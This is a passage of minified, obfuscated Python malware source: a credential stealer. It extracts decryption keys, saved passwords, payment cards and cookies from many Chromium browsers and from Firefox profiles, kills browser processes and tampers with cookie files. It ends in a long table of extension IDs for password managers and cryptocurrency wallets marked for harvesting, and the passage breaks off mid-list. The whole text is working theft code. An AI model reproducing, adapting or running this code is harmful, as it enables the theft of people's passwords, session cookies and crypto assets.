Data'],e:['~/.config/opera/Cookies','~/.config/opera-beta/Cookies','~/.config/opera-developer/Cookies','~/.var/app/com.opera.Opera/config/opera/Cookies','~/.var/app/com.opera.Opera/config/opera-beta/Cookies','~/.var/app/com.opera.Opera/config/opera-developer/Cookies','~/.config/opera/*/Cookies','~/.config/opera-beta/*/Cookies','~/.config/opera-developer/*/Cookies','~/.var/app/com.opera.Opera/config/opera/*/Cookies','~/.var/app/com.opera.Opera/config/opera-beta/*/Cookies','~/.var/app/com.opera.Opera/config/opera-developer/*/Cookies'],f:M(['Opera Software\\Opera *\\Cookies','Opera Software\\Opera *\\Network\\Cookies','Opera Software\\Opera *\\*\\Cookies','Opera Software\\Opera *\\User Data*\\*\\Cookies']),l:['~/Library/Application Support/com.operasoftware.Opera/Cookies','~/Library/Application Support/com.operasoftware.OperaNext/Cookies','~/Library/Application Support/com.operasoftware.OperaDeveloper/Cookies','~/Library/Application Support/com.operasoftware.Opera/*/Cookies','~/Library/Application Support/com.operasoftware.OperaNext/*/Cookies','~/Library/Application Support/com.operasoftware.OperaDeveloper/*/Cookies'],o:M('Opera Software\\Opera *\\Local State'),q:AL,s:Aw,t:AM};super().__init__(browser_name=AM,process_name=AL,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**A)
	class B7(V):
		'Class for Opera GX'
		def __init__(B,login_files=G,cookie_files=G,key_files=G):A={b:[],c:M(['Opera Software\\Opera GX*\\Login Data']),d:['~/Library/Application Support/com.operasoftware.OperaGX/Login Data'],e:[],f:M(['Opera Software\\Opera GX*\\Cookies','Opera Software\\Opera GX*\\Network\\Cookies']),l:['~/Library/Application Support/com.operasoftware.OperaGX/Cookies'],o:M('Opera Software\\Opera GX*\\Local State'),q:AL,s:Aw,t:AM};super().__init__(browser_name='Opera GX',process_name='opera_gx',login_files=login_files,cookie_files=cookie_files,key_files=key_files,**A)
	class B8(V):
		def __init__(C,login_files=G,cookie_files=G,key_files=G):A='brave';B={b:['~/.config/BraveSoftware/Brave-Browser*/*/Login Data','~/.var/app/com.brave.Browser/config/BraveSoftware/Brave-Browser*/*/Login Data'],c:M(['BraveSoftware\\Brave-Browser*\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/BraveSoftware/Brave-Browser*/*/Login Data'],e:['~/.config/BraveSoftware/Brave-Browser*/*/Cookies','~/.var/app/com.brave.Browser/config/BraveSoftware/Brave-Browser*/*/Cookies'],f:M(['BraveSoftware\\Brave-Browser*\\User Data*\\*\\Cookies','BraveSoftware\\Brave-Browser*\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/BraveSoftware/Brave-Browser*/*/Cookies'],o:M('BraveSoftware\\Brave-Browser*\\User Data*\\Local State'),q:A,s:'Brave Safe Storage',t:BB};super().__init__(browser_name=BB,process_name=A,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**B)
	class BC(V):
		'Class for Microsoft Edge'
		def __init__(B,login_files=G,cookie_files=G,key_files=G):A={b:['~/.config/microsoft-edge*/*/Login Data','~/.var/app/com.microsoft.Edge/config/microsoft-edge*/*/Login Data'],c:M(['Microsoft\\Edge*\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/Microsoft Edge*/*/Login Data'],e:['~/.config/microsoft-edge*/*/Cookies','~/.var/app/com.microsoft.Edge/config/microsoft-edge*/*/Cookies'],f:M(['Microsoft\\Edge*\\User Data*\\*\\Cookies','Microsoft\\Edge*\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/Microsoft Edge*/*/Cookies'],o:M('Microsoft\\Edge*\\User Data*\\Local State'),q:'edge',s:'Microsoft Edge Safe Storage',t:Bf};super().__init__(browser_name=Bg,process_name='msedge',login_files=login_files,cookie_files=cookie_files,key_files=key_files,**A)
	class BD(V):
		def __init__(D,login_files=G,cookie_files=G,key_files=G):B='Arc';A='arc';C={b:[],c:M(['Arc\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/Arc/*/Login Data'],e:[],f:M(['Arc\\User Data*\\*\\Cookies','Arc\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/Arc/*/Cookies'],o:M('Arc\\User Data*\\Local State'),q:A,s:'Arc Safe Storage',t:B};super().__init__(browser_name=B,process_name=A,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**C)
	class BE(V):
		def __init__(D,login_files=G,cookie_files=G,key_files=G):B='Dia';A='dia';C={b:[],c:M(['Dia\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/Dia/*/Login Data'],e:[],f:M(['Dia\\User Data*\\*\\Cookies','Dia\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/Dia/*/Cookies'],o:M('Dia\\User Data*\\Local State'),q:A,s:'Dia Safe Storage',t:B};super().__init__(browser_name=B,process_name=A,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**C)
	class BF(V):
		def __init__(D,login_files=G,cookie_files=G,key_files=G):B='Comet';A='comet';C={b:[],c:M(['Comet\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/Comet/*/Login Data'],e:[],f:M(['Comet\\User Data*\\*\\Cookies','Comet\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/Comet/*/Cookies'],o:M('Comet\\User Data*\\Local State'),q:A,s:'Comet Safe Storage',t:B};super().__init__(browser_name=B,process_name=A,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**C)
	class BG(V):
		'Class for Vivaldi Browser'
		def __init__(D,login_files=G,cookie_files=G,key_files=G):B='Vivaldi';A='vivaldi';C={b:['~/.config/vivaldi*/*/Login Data','~/.var/app/com.vivaldi.Vivaldi*/config/vivaldi/*/Login Data'],c:M(['Vivaldi*\\User Data*\\*\\Login Data']),d:['~/Library/Application Support/Vivaldi*/*/Login Data'],e:['~/.config/vivaldi*/*/Cookies','~/.var/app/com.vivaldi.Vivaldi/config/vivaldi*/*/Cookies'],f:M(['Vivaldi*\\User Data*\\*\\Cookies','Vivaldi*\\User Data*\\*\\Network\\Cookies']),l:['~/Library/Application Support/Vivaldi*/*/Cookies'],o:M('Vivaldi*\\User Data*\\Local State'),q:A,s:'Vivaldi Safe Storage',t:B};super().__init__(browser_name=B,process_name=A,login_files=login_files,cookie_files=cookie_files,key_files=key_files,**C)
	for BH in[B3,B8,BC,B6,B7,B5,BD,BE,BF,BG]:
		try:
			O=BH()
			if O.login_files and O.cookie_files:
				A2={}
				if AF(O,Ax)and O.v10_key!=G:A2[Ax]=At.standard_b64encode(O.v10_key).decode(encoding=n,errors=w)
				if AF(O,AA)and O.v11_key!=G:A2[AA]=At.standard_b64encode(O.v11_key).decode(encoding=n,errors=w)
				if AF(O,Ay)and O.osx_keychain!=G:A2[Ay]=O.osx_keychain.decode(encoding=n,errors=w)
				if A2:
					A.makedirs(A1,exist_ok=D)
					with T(A.path.join(A1,f"info-{O.browser_name}.json"),X)as BI:a.dump(A2,BI,indent=4)
				O.export_passwords_to_file(A1);O.export_cards_to_file(A1)
				if load_cookies:
					if kill_process:AZ(O.process_name)
					O.export_cookies_to_file(A1,rename_cookies)
		except E as BJ:C(f"Error: {BJ}");C(Y.format_exc(),D)
def D6(export_path,load_cookies=H,rename_cookies=H,kill_process=H):
	f=b'\x04\x0e';e='sha256';Q=export_path
	try:
		import hmac as S
		class c(E):0
		class d:
			MAGIC1=b'\xf8\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x01'
			def __init__(B,profile_path):B.profile_path=AW(profile_path);C=I(B.profile_path);D=C.split(A.sep);B.process_name=D[-3].lower();E=D[-1].split('.')[0];B.profile_id=f"{B.process_name}-{E}-{k(C)}";B.key4db_file=B.profile_path/Bh;B.logins_file=B.profile_path/Bi;B.cookies_file=B.profile_path/Bj
			def askpass(B):
				A=L
				while D:
					try:C,E=B.getKey(A)
					except c:A=Bo.getpass('Master Password:')
					else:break
				return C
			def decryptPBE(J,decodedItem,masterPassword,globalSalt):
				G=globalSalt;F=masterPassword;A=decodedItem;B=I(A[0][0][0])
				if B=='1.2.840.113549.1.12.5.1.3':'\n                    SEQUENCE {\n                    SEQUENCE {\n                        OBJECTIDENTIFIER 1.2.840.113549.1.12.5.1.3\n                        SEQUENCE {\n                        OCTETSTRING entry_salt\n                        INTEGER 01\n                        }\n                    }\n                    OCTETSTRING encrypted\n                    }\n                    ';C=A[0][0][1][0].asOctets();D=A[0][1].asOctets();E=J.decrypt3DES(G,F,C,D);return E[:24],B
				elif B=='1.2.840.113549.1.5.13':'\n                    SEQUENCE {\n                    SEQUENCE {\n                        OBJECTIDENTIFIER 1.2.840.113549.1.5.13 pkcs5 pbes2\n                        SEQUENCE {\n                        SEQUENCE {\n                            OBJECTIDENTIFIER 1.2.840.113549.1.5.12 pkcs5 PBKDF2\n                            SEQUENCE {\n                            OCTETSTRING 32 bytes, entrySalt\n                            INTEGER 01\n                            INTEGER 20\n                            SEQUENCE {\n                                OBJECTIDENTIFIER 1.2.840.113549.2.9 hmacWithSHA256\n                            }\n                            }\n                        }\n                        SEQUENCE {\n                            OBJECTIDENTIFIER 2.16.840.1.101.3.4.1.42 aes256-CBC\n                            OCTETSTRING 14 bytes, iv \n                        }\n                        }\n                    }\n                    OCTETSTRING encrypted\n                    }\n                    ';assert I(A[0][0][1][0][0])=='1.2.840.113549.1.5.12';assert I(A[0][0][1][0][1][3][0])=='1.2.840.113549.2.9';assert I(A[0][0][1][1][0])=='2.16.840.1.101.3.4.1.42';C=A[0][0][1][0][1][0].asOctets();K=g(A[0][0][1][0][1][1]);H=g(A[0][0][1][0][1][2]);assert H==32;L=o.sha1(G+F).digest();E=o.pbkdf2_hmac(e,L,C,K,dklen=H);M=f+A[0][0][1][1][1].asOctets();D=A[0][1].asOctets();N=AC.new(E,AC.MODE_CBC,M).decrypt(D);return N,B
			def getKey(A,masterPassword=L):
				F=masterPassword
				if not A.key4db_file.exists():raise W(f"key4db not exist: {A.key4db_file}")
				from pyasn1.type.univ import Sequence,OctetString,ObjectIdentifier
				with Aa(I(A.key4db_file))as J:
					B=J.cursor();B.execute("\n                        SELECT item1, item2\n                        FROM metadata\n                        WHERE id = 'password';\n                    ");C=next(B);G,K=C;L=Ay(K);D,H=A.decryptPBE(L,F.encode(),G)
					if D!=b'password-check\x02\x02':raise c()
					B.execute('\n                        SELECT a11, a102\n                        FROM nssPrivate\n                        WHERE a102 = ?;\n                    ',(A.MAGIC1,))
					try:C=next(B);M,O=C
					except StopIteration:raise E('The Firefox database appears to be broken. Try to add a password to rebuild it.')
				N=Ay(M);D,H=A.decryptPBE(N,F.encode(),G);return D,H
			@AP
			def PKCS7pad(b):A=(-J(b)-1)%8+1;return b+BZ([A]*A)
			@AP
			def PKCS7unpad(b,block_size):return b[:-b[-1]]
			@AP
			def decrypt_aes(decoded_item,master_password,global_salt):A=decoded_item;C=A[0][0][1][0][1][0].asOctets();D=g(A[0][0][1][0][1][1]);B=g(A[0][0][1][0][1][2]);assert B==32;E=o.sha1(global_salt+master_password.encode(h)).digest();F=o.pbkdf2_hmac(e,E,C,D,dklen=B);G=f+A[0][0][1][1][1].asOctets();H=A[0][1].asOctets();I=AC.new(F,AC.MODE_CBC,G);return I.decrypt(H)
			@AP
			def decrypt3DES(globalSalt,masterPassword,entrySalt,encryptedData):A=entrySalt;E=o.sha1(globalSalt+masterPassword).digest();C=A+b'\x00'*(20-J(A));B=o.sha1(E+A).digest();F=S.new(B,C+A,o.sha1).digest();G=S.new(B,C,o.sha1).digest();H=S.new(B,G+A,o.sha1).digest();D=F+H;I=D[-8:];K=D[:24];return Az.new(K,Az.MODE_CBC,I).decrypt(encryptedData)
			def decodeLoginData(E,key,data):A=Ay(At.b64decode(data));B=A[0][0].asOctets();C=A[0][1][1].asOctets();D=A[0][2].asOctets();return B,C,D
			def export_passwords(A):
				O='logins'
				if not A.logins_file.exists():raise W(f"logins.json not exist: {A.logins_file}")
				with T(A.logins_file,'r',encoding=n,errors=w)as P:K=a.load(P)
				if O not in K:raise W(f"logins field not exist: {A.logins_file}")
				M=[];B=A.askpass()
				if J(B)==32:A0('Using 3DES (32-byte key, truncated to 24)');F=B[:24];H=Az;N=8
				elif J(B)==48:A0('Using AES-256 (48-byte key, truncated to 32)');F=B[:32];H=AC;N=AC.block_size
				else:raise W(f"Error: Unexpected key length {J(B)}. Not 32 or 48.")
				for Q in K[O]:
					C={}
					for(D,E)in Q.items():
						if D.startswith('encrypted'):
							try:
								if E==G:C[D[9:]]=G
								elif E==L:C[D[9:]]=L
								else:I=A.decodeLoginData(F,E);assert I[0]==A.MAGIC1;R=A.PKCS7unpad(H.new(F,H.MODE_CBC,I[1]).decrypt(I[2]),N);C[D[9:]]=R.decode(encoding=n,errors=w)
							except:pass
						else:C[D]=E
					M.append(C)
				return M
			def export_passwords_to_file(B,filename):
				A=[]
				try:A=B.export_passwords()
				except E as G:C(Y.format_exc(),D);A.append({A9:Y.format_exc()})
				if J(A)>0:
					with T(filename,X)as F:F.write(a.dumps(A,indent=4))
			def export_cookies(B,rename_cookie=H):
				G=[]
				if not B.cookies_file.exists():raise W(f"cookies.sqlite not exist: {B.cookies_file}")
				E=f"{B.cookies_file}~{g(i.time())}"
				if not N(I(B.cookies_file),E):C(f"failed to create a copied cookie file: {E}",D);E=I(B.cookies_file)
				with Aa(E)as L:
					F=L.cursor();F.execute('SELECT * FROM moz_cookies');M=[A[0]for A in F.description]
					for O in F.fetchall():
						J={}
						for(P,Q)in AQ(M):J[Q]=O[P]
						G.append(J)
				K=H
				if rename_cookie:
					try:B.cookies_file.unlink();C(f"Cookie file renamed to {E}");K=D
					except:C(f"failed to delete original cookie file: {B.cookies_file}")
				elif E!=I(B.cookies_file):
					try:A.remove(E)
					except:C(f"failed to delete copied cookie file: {E}")
				return G,K
			def export_cookies_to_file(P,filename,rename_cookie=H):
				O='isSecure';N='expiry';B=filename;I=[];J=H
				try:
					Q,J=P.export_cookies(rename_cookie)
					for A in Q:
						K=A['host']
						if A[N]==0:L=G
						else:L=A[N]
						R=K[0]!='.';S=A['isHttpOnly']!=0;U=A[AR];V=A[m]
						if A[Am]==1:F='lax'
						elif A[Am]==2:F=CH
						elif A[Am]==-1:F=CI
						else:F=CJ
						if O in A:M=A[O]!=0
						elif AT in A:M=A[AT]!=0
						W=A[Al];I.append({CK:K,CL:L,CM:R,CN:S,AR:U,m:V,Am:F,AT:M,CO:H,CP:'0',Al:W})
				except E as b:C(Y.format_exc(),D);I.append({A9:Y.format_exc()})
				if J:B=f"{B}-re.json"
				else:B=f"{B}.json"
				with T(B,X)as Z:Z.write(a.dumps(I,indent=4))
		K=[]
		if F.platform==P or F.platform==A2:K+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\Profiles\\*\\logins.json'));K+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\Profiles\\*\\logins.json'));K+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\Profiles\\*\\logins.json'));K+=B.glob(A.path.expandvars('%APPDATA%\\*\\Profiles\\*\\logins.json'));K+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\Profiles\\*\\logins.json'));K+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\Profiles\\*\\logins.json'))
		elif F.platform==Z:K+=B.glob(A.path.expanduser('~/Library/Application Support/*/Profiles/*/logins.json'));K+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/Profiles/*/logins.json'));K+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/Profiles/*/logins.json'))
		else:K+=B.glob(A.path.expanduser('~/.*/*/?rofiles/*/logins.json'));K+=B.glob(A.path.expanduser('~/.config/*/*/?rofiles/*/logins.json'));K+=B.glob(A.path.expanduser('~/.config/*/*/*/?rofiles/*/logins.json'));K+=B.glob(A.path.expanduser('~/.var/**/?rofiles/*/logins.json'),recursive=D);K+=B.glob(A.path.expanduser('~/snap/**/?rofiles/*/logins.json'),recursive=D)
		if J(K)>0:
			if p==H or Ag in R:j('pyasn1');j('pycryptodome')
			global Ay;global AC,Az;from pyasn1.codec.der.decoder import decode as Ay;from Crypto.Cipher import AES as AC,DES3 as Az;A.makedirs(Q,exist_ok=D)
			for U in K:
				if An in U or Ao in U:continue
				V=AW(U).parent;O=d(V);O.export_passwords_to_file(A.path.join(Q,f"login-{O.profile_id}.json"))
		if load_cookies:
			M=[]
			if F.platform==P or F.platform==A2:M+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\Profiles\\*\\cookies.sqlite'));M+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\Profiles\\*\\cookies.sqlite'));M+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\Profiles\\*\\cookies.sqlite'));M+=B.glob(A.path.expandvars('%APPDATA%\\*\\Profiles\\*\\cookies.sqlite'));M+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\Profiles\\*\\cookies.sqlite'));M+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\Profiles\\*\\cookies.sqlite'))
			elif F.platform==Z:M+=B.glob(A.path.expanduser('~/Library/Application Support/*/Profiles/*/cookies.sqlite'));M+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/Profiles/*/cookies.sqlite'));M+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/Profiles/*/cookies.sqlite'))
			else:M+=B.glob(A.path.expanduser('~/.*/*/?rofiles/*/cookies.sqlite'));M+=B.glob(A.path.expanduser('~/.config/*/*/?rofiles/*/cookies.sqlite'));M+=B.glob(A.path.expanduser('~/.config/*/*/*/?rofiles/*/cookies.sqlite'));M+=B.glob(A.path.expanduser('~/.var/**/?rofiles/*/cookies.sqlite'),recursive=D);M+=B.glob(A.path.expanduser('~/snap/**/?rofiles/*/cookies.sqlite'),recursive=D)
			if J(M)>0:
				A.makedirs(Q,exist_ok=D)
				for b in M:
					if An in b or Ao in b:continue
					V=AW(b).parent;O=d(V);N(O.cookies_file,A.path.join(Q,f"cookie-{O.profile_id}.sqlite"))
					if kill_process:AZ(O.process_name)
					O.export_cookies_to_file(A.path.join(Q,f"cookie-{O.profile_id}"),rename_cookies)
	except E as l:C(f"Error: {l}");C(Y.format_exc(),D)
def A_(target_path,spf_export_path,load_cookies=H,rename_cookies=H,kill_process=H):
	l='Cookies';V=spf_export_path;S=target_path;K=[]
	if F.platform==P or F.platform==A2:K+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\Login Data'));K+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\Login Data'));K+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\*\\Login Data'));K+=B.glob(A.path.expandvars('%LOCALAPPDATA%\\*\\*\\*\\User Data*\\*\\Login Data'));K+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\Login Data'));K+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\Login Data'));K+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\*\\Login Data'));K+=B.glob(A.path.expandvars('%APPDATA%\\*\\*\\*\\User Data*\\*\\Login Data'))
	elif F.platform==Z:K+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/Login Data'));K+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/Login Data'));K+=B.glob(A.path.expanduser('~/Library/Application Support/*/*/*/*/Login Data'))
	else:K+=B.glob(A.path.expanduser('~/.*/*/Login Data'));K+=B.glob(A.path.expanduser('~/.config/*/*/Login Data'));K+=B.glob(A.path.expanduser('~/.config/*/*/*/Login Data'));K+=B.glob(A.path.expanduser('~/.var/**/Login Data'),recursive=D);K+=B.glob(A.path.expanduser('~/snap/**/Login Data'),recursive=D);K+=B.glob('/mnt/*/Users/*/AppData/*/*/*/Login Data');K+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/Login Data');K+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/*/Login Data');K+=B.glob('/mnt/*/Users/*/AppData/*/*/*/*/User Data*/*/Login Data')
	if J(K)==0:return
	A.makedirs(S,exist_ok=D);A.makedirs(V,exist_ok=D);W=[]
	for U in K:
		if An in U or Ao in U:continue
		L=A.path.dirname(U)
		try:
			a=k(L);W.append(f"{L} #{a}");b=U.split(A.sep);M=b[-4]if CS in L else b[-3]
			if M==CT:M=BB
			elif M==CU:M=BA
			elif M==Bf or M==CV:M=Bg
			O=A.path.basename(L)
			if O==Ai:O=0
			elif O.startswith(Aj):O=O[8:]
			elif O.endswith(Ak):O=O[:-8]
			Q=f"{M}-{O}-{a}"
			if U.startswith('/mnt/'):Q='mnt$'+Q
			if A.path.isfile(U):N(U,A.path.join(S,f"login-{Q}.db"))
			c=A.path.join(L,CR)
			if A.path.isfile(c):N(c,A.path.join(S,f"webdata-{Q}.db"))
			d=A.path.join(L,'Preferences');e=A.path.join(L,'Secure Preferences')
			if A.path.isfile(d):N(d,A.path.join(V,f"{Q}-p.json"))
			if A.path.isfile(e):N(e,A.path.join(V,f"{Q}-s.json"))
			if load_cookies:
				R=A.path.join(L,l)
				if not A.path.isfile(R):f=B.glob(A.path.join(L,CQ,l));R=f[0]if J(f)>0 else G
				if R!=G and A.path.isfile(R):
					if kill_process:AZ(M.lower())
					Y=f"{R}~{g(i.time())}";h=H
					if rename_cookies:
						try:A.rename(R,Y);C(f"Cookie file renamed to {Y}");h=D
						except E as m:C(f"Failed to rename: {R}: {m}")
					if h:N(Y,A.path.join(S,f"cookie-{Q}-re.db"))
					else:N(R,A.path.join(S,f"cookie-{Q}.db"))
		except E as j:W.append(f"{L}: {j}");C(f"Error {L}: "+I(j))
	if A.path.isdir(S):
		with T(A.path.join(S,'_chromium_profiles.txt'),X)as n:n.write(A1.join(W))
def D7(target_path,local_storage_export_path):
	AV='Sync Extension Settings';AT='Local Extension Settings';AS='Coinbase';AR='Xverse';AQ='MetaMask';AP='TronLink';AO='MetaMask-Edge';AN='Phantom';AM='ZohoVault';AL='MultiPassword';AK='ProtonPass';AJ='Keeper';AH='RoboForm';AG='NordPassLegacy';AF='1PasswordEdge';AE='1PasswordBeta';AD='dmkamcknogkgcdfhhbddcghachkejeap';AC='acmacodkjbdgmoleebolmdjonilkdbch';AB='idnnbdplmphpflfnlkomgpfbpcgelopg';AA='nkbihfbeogaeaoehlefnkodbefgpgknn';A9='mcohilncbfahbmgdjkbpemcciiolgcge';A8='ibnejdfjmmkpcnlpebklmnkoeoihofec';A7='egjidjbpglichdcondbcbdnbeeppgdph';A6='ejbalbakoplchlghecdalmeeeajnimhm';A5='bfnaelmomeimhlpmgjnjophhpkkoljpa';A4='igkpcodhieompeloncfnbekccinhapdb';A3='cnlhokffphohmfcddnibpohmkdfafdli';A0='ghmbeldphafepmbegfdlkpapadhbakde';z='nngceckbapebfimnlniiiahkandclblb';y='bfogiafebfohielmmehodmfbbebbbpei';x='pnlccmojcmeohlpggmfnbbiapkmbliob';w='fooolghllnmhmmndgjiamiiodkpenpbb';v='dppgmdbiimibapkepcbdbmkaabgiofem';u='khgocmkkpikpnmmkgmdnfckapcdkgfaf';n=local_storage_export_path;m='IndexedDB';l='1PasswordNightly';j='ehpbfbahieociaeckccnklpdcmfaeegd';i='eiaeiblijfjekdanodkjadfinkhbfgcd';h='fdjamakpfbbddfjaooikfcpapjohcfmg';g='hdokiejnpimakedhajhdlcegeplioahd';f='gejiddohjgogedgjnonbofjigllpkmbf';e='aeblfdkhhhdcdjpifhhbdiojplfjncoa';U=target_path;S='hnfanknocfeofbddgcijnmhnfnkdnaad';o={e:Ap,f:l,u:AE,v:AF,g:BC,h:Aq,i:AI,w:AG,x:AH,y:AJ,z:AU,A0:AK,'hlcjpjebakkiaolkpceofenleehjgeca':'Passwarden','hihnblnamcfdfdjamdhhcgnpmkhmecjm':'mSecure','folnjigffmbjmcjgmbbfcpleeddaedal':'LogMeOnce','njimencmbpfibibelblbbabiffimoajp':'TotalPassword','deelhmmhejpicaaelihagchjjafjapjc':'MEGAPass','fjbgpaheigpmkbdkdfghmkbnkpeofmhh':'Aura','lgbjhdkjmpgjgcbcdlhkokkckpjmedgc':'DualSafe','mmhlniccooihdimnnjhamobppdhaolme':'Kee',A3:AL,'kmcfomidfpdkfieipokbalgegidffkal':'Enpass','nhhldecdfagpbfggphklkaeiocfnaafm':'FreePasswordManager','khhapgacijodhjokkcjmleaempmchlem':'ESET','didegimhafipceonhjepacocaffmoppf':'Passbolt','jgnfghanfbjmimbdmnjfofnbcgpkbegj':'KeePassHelper','blgcbajigpdfohpgcmbbfnphcgifjopc':'ExpressVPNKeys','hldllnfgjbablcfcdcjldbbfopmohnda':'pCloudPass','bmhejbnmpamgfnomlahkonpanlkcfabg':'DropboxPasswords','pejdijmoenmkgeppbflobdenhhabjlaj':'iCloudPasswords',A4:AM,Bk:Bl,j:Ar,'dphoaaiomekdhacmfoblfblmncpnbahm':'ChromeKeePass','oboonakemofpalcgghocfoadofidjkkk':'KeePassXC','aeachknmefphepccionboohckonoeemg':'Coin98','aholpfdialjgjfhomihkjbmgjidlcdno':'Exodus',A5:AN,A6:AO,'ejjladinnckdgjemekebdpeokbikhfci':'PetraAptos',A7:'Trust','fhbohimaelbohpjbbldcngcnapndodjp':'Binance','gjdfdfnbillbflbkmldbclkihgajchbg':'Termux','hifafgmccdpekplomjjkcfgodnhcellj':'Crypto.com',S:'CoinBase',A8:AP,'lgmpcpglpngdoalbgeoldeajfclnhafa':'Safepal',A9:'OKX',AA:AQ,'ljfoeinjpaedjfecbmggjgodbgkmjkjk':'MetaMask-Flask','nphplpgoakhhjchkkhmiggakijnkhfnd':'Ton','pdliaogehgdbhbnmkklieghmmjkpigpa':'ByBit','phkbamefinggmakgklpkljjmgibohnba':'Pontem','kkpllkodjeloidieedojogacfhpaihoh':'Enkrypt','agoakfejjabomempkjlepdflaleeobhb':'Core-Crypto','jiidiaalihmmhddjgbnbgdfflelocpak':'Bitget','kgdijkcfiglijhaglibaidbipiejjfdp':'Cirus','kkpehldckknjffeakihjajcjccmcjflh':'HBAR',AB:AR,'fccgmnglbhajioalokbcidhcaikhlcpm':'Zapit','fijngjgcjhjmmpcmkeiomlglpeiijkld':'Talisman','enabgbdfcbaehmbigakijjabdpdnimlg':'Manta','onhogfjeacnfoofkfgppdlbmlmnplgbn':'Sub-Polkadot','amkmjjmmflddogmhpjloimipbofnfjih':'Wombat','glmhbknppefdmpemdmjnjlinpbclokhn':'Orange','hmeobnfnfcmdkdcmlblgagmfpfboieaf':'XDEFI',AC:'Rabby','fcfcfllfndlomdhbehjjcoimbgofdncg':'LeapCosmos','anokgmphncpekkhclmingpimjmcooifb':'Compass-Sei','epapihdplajcdnnkdeiahlgigofloibg':'Sender','efbglgofoippbgcjepnhiblaibcnclgk':'Martian','ldinpeekobnhjjdofggfgjlcehhmanlj':'Leather','lccbohhgfkdikahanoclbdmaolidjdfl':'Wigwam','abkahkcbhngaebpcgfmhkoioedceoigp':'Casper','bhhhlbepdkbapadjdnnojkbgioiodbic':'Solflare','klghhnkeealcohjjanjjdaeeggmfmlpl':'Zerion','lnnnmfcpbkafcpgdilckhmhbkkbpkmid':'Koala','ibljocddagjghmlpgihahamcghfggcjc':'Virgo','ppbibelpcjmhbdihakflkdcoccbgbkpo':'UniSat','afbcbjpbpfadlkmhmclhkeeodmamcflc':'Math','ebfidpplhabeedpnhjnobghokpiioolj':'Fewcha-Move','fopmedgnkfpebgllppeddmmochcookhc':'Suku','gjagmgiddbbciopjhllkdnddhcglnemk':'Hashpack','jnlgamecbpmbajjfhmmmlhejkemejdma':'Braavos','pgiaagfkgcbnmiiolekcfmljdagdhlcm':'Stargazer','khpkpbbcccdmmclmpigdgddabeilkdpd':'Suiet','kilnpioakcdndlodeeceffgjdpojajlo':'Aurox','bopcbmipnjdcdfflfgjdgdjejmgpoaab':'Block','kmhcihpebfmpgmihbkipmjlmmioameka':'Eternl','aflkmfhebedbjioipglgcbcmnbpgliof':'Backpack','ajkifnllfhikkjbjopkhmjoieikeihjb':'Moso','pfccjkejcgoppjnllalolplgogenfojk':'Tomo','jaooiolkmfcmloonphpiiogkfckgciom':'Twetch','kmphdnilpmdejikjdnlbcnmnabepfgkh':'OsmWallet','hbbgbephgojikajhfbomhlmmollphcad':'Rise','nbdhibgjnjpnkajaghbffjbkcgljfgdi':'Ramper','fldfpgipfncgndfolcbkdeeknbbbnhcc':'MyTon','jnmbobjmhlngoefaiojfljckilhhlhcj':'OneKey','fcckkdbjnoikooededlapcalpionmalo':'MOBOX','gadbifgblmedliakbceidegloehmffic':'Paragon','ebaeifdbcjklcmoigppnpkcghndhpbbm':'SenSui','opfgelmcmbiajamepnmloijbpoleiama':'Rainbow','jfflgdhkeohhkelibbefdcgjijppkdeb':'OrdPay','kfecffoibanimcnjeajlcnbablfeafho':'Libonomy','opcgpfmipidbgpenhmajoajpbobppdil':'Slush','penjlddjkjgpnkllboccdgccekpkcbin':'OpenMask','kbdcddcmgoplfockflacnnefaehaiocb':'Shell','abogmiocnneedmmepnohnhlijcjpcifd':'Blade','omaabbefbmiijedngplfjmnooppbclkk':'Tonkeeper','cnncmdhjacpkmjmkcafchppbnpnhdmon':'HAVAH','eokbbaidfgdndnljmffldfgjklpjkdoi':'Fluent','fnjhmkhhmkbjkkabndcnnogagogbneec':'Ronin',AD:'Keplr','dlcobpjiigpikoobohmabehhmhfoodbb':'ArgentX','aiifbnbfobpmeekipheeijimdpnlpgpp':'Station','eajafomhmkipbjmfmhebemolkcicgfmd':'Taho','mkpegjkblkkefacfnmkajcjmabijhclg':'MagicEden','ffbceckpkpbcmgiaehlloocglmijnpmp':'Initia','lpfcbjknijpeeillifnkikgncikgfhdo':'Nami','fpkhgmpbidmiogeglndfbkegfdlnajnf':'Cosmostation','kppfdiipphfccemcignhifpjkapfb